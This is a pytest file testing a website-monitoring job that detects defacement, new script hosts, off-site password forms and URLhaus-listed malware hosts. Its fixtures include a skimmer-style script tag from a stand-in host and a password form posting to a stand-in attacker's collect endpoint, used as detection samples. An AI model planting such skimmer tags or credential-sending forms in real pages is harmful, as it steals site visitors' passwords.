"""Tests for the site content watch as a job, against the fake test site: the first look is a quiet
baseline, a hijack shape becomes one issue and one alert (not one per look), a critical one goes
out through quiet hours, the issue closes when the page is back and alerts again if it returns,
"This change is ours" makes the new page the baseline, a host marked as expected stays quiet, a
site that is down is skipped, paused and pending apps are never looked at, the timer and the
light worker. And the list of malware addresses: a hit with a mocked download, a list that can't
be reached, no list set up.

Uses: worker.jobs.site_watch, worker (light, main), app.models, app.services, the API client,
tests.site_watch_helpers, tests.drift_helpers (add_app), respx, the fake test site.
Used by: pytest.
"""

from collections.abc import Iterator
from datetime import UTC, datetime, timedelta

import httpx
import pytest
import respx
from sqlalchemy import select
from sqlalchemy.orm import Session

from app.db import utcnow
from app.models import (
    App,
    AppPage,
    CheckResult,
    Finding,
    Job,
    ListedHost,
    SiteWatch,
    SiteWatchPage,
    ThreatFeed,
)
from app.services import schedules
from app.services.alerts import ALL_KINDS, DEFAULT_OFF, urgent
from app.services.issue_status import set_status
from core.codes import resolve
from core.config import get_settings
from tests.drift_helpers import add_app
from tests.helpers import client, setup_admin
from tests.site.server import FakeSite
from tests.site_watch_helpers import (
    ALERT_KIND,
    EVIL,
    LOGIN_FORM,
    alerts,
    look,
    replaced_page,
    shop_page,
)
from worker import light
from worker.jobs.site_watch import findings as say
from worker.jobs.site_watch import listed
from worker.jobs.site_watch.run import KIND, STALE, queue_due_site_watch
from worker.jobs.threats import run as threat_run
from worker.main import run_one
from worker.queue import enqueue

NOW = datetime(2026, 11, 17, 12, tzinfo=UTC)
LIST_URL = "https://urlhaus-api.abuse.ch/v2/files/exports/SECRET-KEY-123/hostfile.txt"
SKIM_TAG = '<script src="https://cdn.skim.example/x.js"></script>'
EVIL_FORM = f'<form action="https://{EVIL}/collect" method="post"><input type="password"></form>'


@pytest.fixture
def shop(db: Session, good_app: FakeSite, allow_local: None) -> App:
    """An app on the fake site, whose home page is the shop's page, looked at once."""
    good_app.changes["home_html"] = shop_page()
    app = add_app(db, good_app.url, "Fake shop")
    assert look(db, app) == []
    return app


@pytest.fixture
def list_set(monkeypatch: pytest.MonkeyPatch) -> Iterator[None]:
    monkeypatch.setenv("SITE_LIST_URL", LIST_URL)
    get_settings.cache_clear()
    yield
    get_settings.cache_clear()


def read_list(db: Session, answer: httpx.Response, now: datetime = NOW) -> None:
    """One download of the list, answered by `answer`."""
    with respx.mock() as router, httpx.Client() as http:
        router.get(LIST_URL).mock(return_value=answer)
        listed.refresh(db, http, now)


def addresses(*hosts: str) -> httpx.Response:
    """A list in the plain shape: one address a line."""
    lines = "".join(f"http://{h}/bad.exe\n" for h in hosts)
    return httpx.Response(200, text="# malware addresses\n" + lines)


def queued(db: Session) -> list[int]:
    jobs = db.scalars(select(Job).where(Job.kind == KIND, Job.status == "queued").order_by(Job.id))
    return [job.payload["app_id"] for job in jobs]


def finish_all(db: Session, at: datetime) -> None:
    """Stand in for the worker: every queued look ran at `at`."""
    for job in db.scalars(select(Job).where(Job.kind == KIND, Job.status == "queued")):
        app_id = job.payload["app_id"]
        row = db.get(SiteWatch, app_id) or SiteWatch(app_id=app_id, state={})
        row.checked_at = at
        db.add(row)
        job.status = "done"
    db.commit()


# --- one look after another ----------------------------------------------------------------------


def test_the_first_look_is_quiet_and_keeps_no_page_text(
    db: Session, shop: App, good_app: FakeSite
) -> None:
    assert alerts(db) == [] and db.query(Finding).count() == 0
    row = db.get_one(SiteWatch, shop.id)
    assert row.state == {"url": good_app.url, "pages": 1, "unread": 0, "list": "none"}
    page = db.query(SiteWatchPage).one()
    assert page.url == f"{good_app.url}/" and page.baseline == page.seen
    assert page.baseline["title"] == "Fake shop" and "mug" not in str(page.baseline)
    assert look(db, shop) == [] and alerts(db) == []
    # What the Security page reads: one row per app, however many looks.
    result = db.query(CheckResult).filter_by(app_id=shop.id, source=say.SOURCE).one()
    assert result.data == {"pages": 1, "unread": 0, "list": "none"}
    assert result.at == db.get_one(SiteWatch, shop.id).checked_at


def test_a_form_that_sends_passwords_away_is_one_issue_and_one_alert_sent_at_once(
    db: Session, shop: App, good_app: FakeSite
) -> None:
    good_app.changes["home_html"] = shop_page(body=EVIL_FORM)
    (issue,) = look(db, shop)
    assert (issue.check_id, issue.severity) == (say.OFFSITE_FORM, "critical")
    assert resolve(issue.check_id, issue.category).code == "SF-DET-601"
    assert issue.confidence == 3 and "form" in issue.confidence_reason  # strong
    (alert,) = alerts(db)
    assert alert.severity == "critical" and alert.finding_id == issue.id
    assert alert.title == f"Fake shop: A new form sends a password to {EVIL}"
    assert urgent(alert.kind, alert.severity)  # through quiet hours and the rate limit
    # Not on every look: the issue stays, the alert is the one.
    for _ in range(3):
        assert [f.id for f in look(db, shop)] == [issue.id]
    (alert,) = alerts(db)
    assert (alert.repeats or 1) == 1
    assert db.query(Finding).count() == 1


def test_the_alert_kind_is_on_by_default(db: Session) -> None:
    assert ALERT_KIND in ALL_KINDS and ALERT_KIND not in DEFAULT_OFF
    assert not urgent(ALERT_KIND, "medium")


def test_a_script_from_a_new_host_alerts_under_the_normal_rules(
    db: Session, shop: App, good_app: FakeSite
) -> None:
    good_app.changes["home_html"] = shop_page(head=SKIM_TAG)
    (issue,) = look(db, shop)
    assert (issue.check_id, issue.severity, issue.location) == (
        say.NEW_SCRIPT_HOST,
        "medium",
        "cdn.skim.example",
    )
    assert issue.confidence == 2 and "redesign" in issue.confidence_hint  # plausible
    (alert,) = alerts(db)
    assert alert.severity == "medium" and not urgent(alert.kind, alert.severity)


def test_a_host_an_earlier_scan_recorded_is_not_new(
    db: Session, shop: App, good_app: FakeSite
) -> None:
    script = {"url": "https://cdn.skim.example/x.js", "host": "cdn.skim.example"}
    visit = {
        "pages": [{"url": shop.url, "status": 200, "scripts": [{**script, "third_party": True}]}]
    }
    db.add(CheckResult(app_id=shop.id, source="page_visit", data=visit))
    db.commit()
    good_app.changes["home_html"] = shop_page(head=SKIM_TAG)
    assert look(db, shop) == [] and alerts(db) == []


def test_the_issue_closes_when_the_page_is_back_and_alerts_again_if_it_returns(
    db: Session, shop: App, good_app: FakeSite
) -> None:
    good_app.changes["home_html"] = replaced_page("Hacked by n0body")
    found = {f.check_id for f in look(db, shop)}
    assert found == {say.DEFACED, say.NOT_SAME_SITE}
    assert len(alerts(db)) == 2
    good_app.changes["home_html"] = shop_page()
    assert look(db, shop) == []
    assert {f.status for f in db.query(Finding)} == {"fixed"}
    good_app.changes["home_html"] = replaced_page("Hacked by n0body")
    assert {f.check_id for f in look(db, shop)} == found
    again = alerts(db)[2:]
    assert len(again) == 2 and all("came back" in a.title for a in again)
    assert {a.kind for a in again} == {ALERT_KIND}


def test_a_site_that_is_down_is_skipped_and_its_issues_stay(
    db: Session, shop: App, good_app: FakeSite
) -> None:
    good_app.changes["home_html"] = shop_page(body=EVIL_FORM, head=SKIM_TAG)
    assert len(look(db, shop)) == 2
    good_app.changes.update({"status": 503})
    assert len(look(db, shop)) == 2  # not seen, not fixed
    assert db.get_one(SiteWatch, shop.id).state["unread"] == 1
    assert len(alerts(db)) == 2 and db.query(Finding).filter_by(check_id="uptime.down").count() == 0


def test_a_week_without_a_look_or_a_new_address_starts_a_new_baseline(
    db: Session, shop: App, good_app: FakeSite
) -> None:
    good_app.changes["home_html"] = replaced_page()
    later = utcnow() + STALE + timedelta(hours=1)
    assert look(db, shop, now=later) == [] and alerts(db) == []
    assert db.query(SiteWatchPage).one().baseline["title"] == "Welcome"


def test_each_watched_page_has_its_own_baseline(
    db: Session, good_app: FakeSite, allow_local: None
) -> None:
    good_app.changes["home_html"] = shop_page()
    good_app.changes["pages"] = {"/account": shop_page("Your account", body=LOGIN_FORM)}
    app = add_app(db, good_app.url, "Fake shop")
    app.pages.append(AppPage(url=f"{good_app.url}/account", label=""))
    db.commit()
    assert look(db, app) == []
    assert db.query(SiteWatchPage).count() == 2
    good_app.changes["pages"] = {"/account": replaced_page("Sign in")}
    (issue,) = look(db, app)
    assert issue.check_id == say.NOT_SAME_SITE and issue.location == f"{good_app.url}/account"
    # A page taken off the app's list is no longer watched, and its issue closes.
    app.pages.clear()
    db.commit()
    assert look(db, app) == [] and db.query(SiteWatchPage).count() == 1


# --- "This change is ours" and Mark as expected --------------------------------------------------


def test_this_change_is_ours_makes_the_new_page_the_baseline(
    db: Session, shop: App, good_app: FakeSite
) -> None:
    c = client()
    setup_admin(c)
    good_app.changes["home_html"] = replaced_page("Fake shop, the new look", LOGIN_FORM)
    issues = {f.check_id: f for f in look(db, shop)}
    assert set(issues) == {say.NOT_SAME_SITE, say.NEW_FORM}
    r = c.post(f"/api/issues/{issues[say.NOT_SAME_SITE].id}/accept-change")
    assert r.status_code == 200, r.text
    assert r.json()["status"] == "fixed" and r.json()["manual_fixed"] is True
    db.expire_all()
    # One baseline holds the whole page: the other issue on it closed too.
    assert {f.status for f in db.query(Finding)} == {"fixed"}
    assert db.query(SiteWatchPage).one().baseline["title"] == "Fake shop, the new look"
    before = len(alerts(db))
    assert look(db, shop) == [] and len(alerts(db)) == before
    assert not db.query(Finding).filter(Finding.manual_fixed.is_(True)).count()  # confirmed
    # The old page is now the odd one out.
    good_app.changes["home_html"] = shop_page()
    assert say.NOT_SAME_SITE in {f.check_id for f in look(db, shop)}


def test_accepting_a_script_host_adds_it_for_every_page(
    db: Session, shop: App, good_app: FakeSite
) -> None:
    c = client()
    setup_admin(c)
    good_app.changes["home_html"] = shop_page(head=SKIM_TAG)
    (issue,) = look(db, shop)
    assert c.post(f"/api/issues/{issue.id}/accept-change").status_code == 200
    db.expire_all()
    assert "cdn.skim.example" in db.query(SiteWatchPage).one().baseline["hosts"]
    assert look(db, shop) == [] and len(alerts(db)) == 1


def test_a_host_marked_as_expected_stays_quiet(db: Session, shop: App, good_app: FakeSite) -> None:
    good_app.changes["home_html"] = shop_page(head=SKIM_TAG)
    (issue,) = look(db, shop)
    set_status(db, issue, "expected")
    db.commit()
    for _ in range(2):
        assert look(db, shop) == []
    assert db.get_one(Finding, issue.id).status == "expected" and len(alerts(db)) == 1


def test_only_an_open_issue_of_the_watch_can_be_accepted_and_none_has_a_recheck(
    db: Session, shop: App, good_app: FakeSite
) -> None:
    c = client()
    setup_admin(c)
    other = Finding(
        app_id=shop.id,
        fingerprint="fp",
        source="headers",
        check_id="headers.csp_missing",
        category="security",
        severity="medium",
        title="No Content-Security-Policy",
    )
    db.add(other)
    db.commit()
    assert c.post(f"/api/issues/{other.id}/accept-change").status_code == 422
    good_app.changes["home_html"] = shop_page(head=SKIM_TAG)
    (issue,) = look(db, shop)
    r = c.post(f"/api/issues/{issue.id}/recheck")
    assert r.status_code == 400 and "looks again by itself" in r.text
    assert c.post(f"/api/issues/{issue.id}/accept-change").status_code == 200
    assert c.post(f"/api/issues/{issue.id}/accept-change").status_code == 422  # already closed
    assert c.post("/api/issues/999999/accept-change").status_code == 404


# --- which apps, and when ------------------------------------------------------------------------


def test_looks_are_spread_out_one_app_per_pass(db: Session) -> None:
    now = utcnow()
    apps = [add_app(db, f"https://app{n}.example", f"app{n}") for n in range(3)]
    queue_due_site_watch(db, now=now)
    queue_due_site_watch(db, now=now)  # one is waiting: nothing more is queued
    assert queued(db) == [apps[0].id]
    for minute in (1, 2, 3, 4):
        finish_all(db, now + timedelta(minutes=minute - 1))
        queue_due_site_watch(db, now=now + timedelta(minutes=minute))
    assert db.query(Job).filter_by(kind=KIND).count() == 3  # each app once, then nothing is due
    finish_all(db, now + timedelta(minutes=3))
    queue_due_site_watch(db, now=now + timedelta(minutes=31))
    assert queued(db) == [apps[0].id]  # half an hour after its own look, the oldest first


def test_paused_pending_preview_and_repo_only_apps_are_never_looked_at(db: Session) -> None:
    parent = add_app(db, "https://shop.example")
    add_app(db, "https://pr-1.shop.example", "preview", parent_id=parent.id)
    pending = add_app(db, "https://new.example", "pending", status="pending")
    paused = add_app(db, "https://old.example", "paused", status="paused")
    add_app(db, "", "repo only", repo="acme/shop")
    for _ in range(4):
        queue_due_site_watch(db)
        finish_all(db, utcnow())
    assert [j.payload["app_id"] for j in db.query(Job).filter_by(kind=KIND)] == [parent.id]
    # A look queued before the app was paused makes no request and leaves no row.
    for app in (pending, paused):
        assert look(db, app) == [] and db.get(SiteWatch, app.id) is None


def test_the_timer_is_half_an_hour_and_can_be_off(db: Session) -> None:
    add_app(db, "https://shop.example")
    assert schedules.minutes(db, schedules.SITE_WATCH) == 30
    with pytest.raises(schedules.ScheduleInvalid):
        schedules.save(db, schedules.SITE_WATCH, 5)
    schedules.save(db, schedules.SITE_WATCH, 0)
    queue_due_site_watch(db)
    assert queued(db) == []
    schedules.save(db, schedules.SITE_WATCH, 15)
    queue_due_site_watch(db)
    assert len(queued(db)) == 1


def test_the_schedules_page_lists_the_watch_with_its_last_look(db: Session, shop: App) -> None:
    c = client()
    setup_admin(c)
    rows = {r["key"]: r for r in c.get("/api/schedules").json()["checks"]}
    row = rows["site_watch"]
    assert row["label"] == "Site content watch" and row["minutes"] == 30
    assert row["can_turn_off"] and row["last_at"] is not None and row["next_at"] is not None


def test_the_light_worker_queues_and_runs_the_job(
    db: Session, good_app: FakeSite, allow_local: None, monkeypatch: pytest.MonkeyPatch
) -> None:
    app = add_app(db, good_app.url)
    for other in ("health", "cloud_checks", "threat_sync", "latest", "drift"):
        monkeypatch.setattr(light, f"queue_due_{other}", lambda db: None)
    light.housekeeping(db)
    assert queued(db) == [app.id] and KIND in light.LIGHT_KINDS
    assert run_one(db, kinds=light.LIGHT_KINDS)
    job = db.query(Job).filter_by(kind=KIND).one()
    assert job.status == "done" and db.get_one(SiteWatch, app.id).checked_at is not None


# --- the list of malware addresses ---------------------------------------------------------------


def test_a_host_on_the_list_is_critical_proven_and_alerts_once(
    db: Session, list_set: None, good_app: FakeSite, allow_local: None
) -> None:
    app = add_app(db, good_app.url, "Fake shop")
    read_list(db, addresses("other.example", "127.0.0.1"))
    assert db.query(ListedHost).count() == 2
    good_app.changes["status"] = 503  # the site gives no answer: the list is still compared
    (issue,) = look(db, app)
    assert (issue.check_id, issue.severity, issue.location) == (say.LISTED, "critical", "127.0.0.1")
    assert resolve(issue.check_id, issue.category).code == "SF-DET-610"
    assert issue.confidence == 4 and issue.confidence_reason == "The domain is on the URLhaus list."
    assert issue.evidence["list"] == "URLhaus"
    assert db.get_one(SiteWatch, app.id).state["list"] == "listed"
    (alert,) = alerts(db)
    assert urgent(alert.kind, alert.severity)
    assert len(look(db, app)) == 1 and len(alerts(db)) == 1
    c = client()
    setup_admin(c)
    assert c.post(f"/api/issues/{issue.id}/accept-change").status_code == 422  # the list decides
    # Off the list at the next download: the issue closes.
    read_list(db, addresses("other.example"))
    assert look(db, app) == [] and db.get_one(Finding, issue.id).status == "fixed"


def test_www_and_the_bare_name_are_one_host_on_the_list(db: Session) -> None:
    db.add_all([ListedHost(host="fakeshop.test"), ListedHost(host="www.other.test")])
    db.commit()
    assert listed.listed_as(db, "WWW.fakeshop.test.") == "fakeshop.test"
    assert listed.listed_as(db, "other.test") == "www.other.test"
    assert listed.listed_as(db, "shop.fakeshop.test") == "" and listed.listed_as(db, "") == ""


def test_a_list_that_cant_be_reached_says_so_and_breaks_nothing(
    db: Session, list_set: None, good_app: FakeSite, allow_local: None
) -> None:
    good_app.changes["home_html"] = shop_page()
    app = add_app(db, good_app.url, "Fake shop")
    read_list(db, addresses("127.0.0.1"))
    assert [f.check_id for f in look(db, app)] == [say.LISTED]
    read_list(db, httpx.Response(403, text="Auth-Key missing"), NOW + timedelta(hours=1))
    feed = db.get_one(ThreatFeed, listed.FEED)
    assert feed.status == "failed" and "403" in feed.error and "SECRET" not in feed.error
    assert db.query(ListedHost).count() == 1  # the last list is kept
    c = client()
    setup_admin(c)
    feeds = {f["name"]: f for f in c.get("/api/threats/summary").json()["feeds"]}
    assert feeds[listed.FEED]["label"] == "The list of malware addresses"
    # Couldn't check the list: the open issue stays, nothing new is said about it, and the
    # pages are still read and compared.
    good_app.changes["home_html"] = shop_page(body=EVIL_FORM)
    assert {f.check_id for f in look(db, app)} == {say.LISTED, say.OFFSITE_FORM}
    assert db.get_one(SiteWatch, app.id).state == {
        "url": good_app.url,
        "pages": 1,
        "unread": 0,
        "list": "unread",
    }
    assert len(alerts(db)) == 2
    # The next good download clears it.
    read_list(db, addresses("other.example"), NOW + timedelta(hours=2))
    assert db.get_one(ThreatFeed, listed.FEED).status == "ok"
    assert [f.check_id for f in look(db, app)] == [say.OFFSITE_FORM]


def test_a_list_never_downloaded_is_unread_not_clean(
    db: Session, list_set: None, good_app: FakeSite, allow_local: None
) -> None:
    app = add_app(db, good_app.url)
    assert look(db, app) == [] and db.get_one(SiteWatch, app.id).state["list"] == "unread"


def test_an_unchanged_list_keeps_its_hosts(db: Session, list_set: None) -> None:
    read_list(db, httpx.Response(200, text="127.0.0.1 bad.example\n", headers={"ETag": "v1"}))
    with respx.mock() as router, httpx.Client() as http:
        route = router.get(LIST_URL).mock(return_value=httpx.Response(304))
        listed.refresh(db, http, NOW + timedelta(hours=1))
    assert route.calls.last.request.headers["If-None-Match"] == "v1"
    assert [h.host for h in db.query(ListedHost)] == ["bad.example"]
    assert db.get_one(ThreatFeed, listed.FEED).status == "ok"


def test_with_no_list_set_up_nothing_is_downloaded_or_kept(
    db: Session, good_app: FakeSite, allow_local: None, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.delenv("SITE_LIST_URL", raising=False)
    get_settings.cache_clear()
    db.add(ListedHost(host="127.0.0.1"))
    db.commit()
    with respx.mock() as router, httpx.Client() as http:  # any request would fail the test
        listed.refresh(db, http, NOW)
        assert not router.calls
    assert db.query(ListedHost).count() == 0 and db.get(ThreatFeed, listed.FEED) is None
    app = add_app(db, good_app.url)
    assert look(db, app) == [] and db.get_one(SiteWatch, app.id).state["list"] == "none"


def test_the_threat_sync_downloads_the_list(
    db: Session, list_set: None, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(threat_run, "refresh_exploit_data", lambda **_: [])
    with respx.mock(assert_all_called=False) as router:
        router.get(LIST_URL).mock(return_value=addresses("bad.example"))
        threat_run.run_threat_sync(db, enqueue(db, threat_run.KIND), now=NOW)
    assert [h.host for h in db.query(ListedHost)] == ["bad.example"]
    assert db.get_one(ThreatFeed, listed.FEED).data == {"hosts": 1, "name": "URLhaus"}
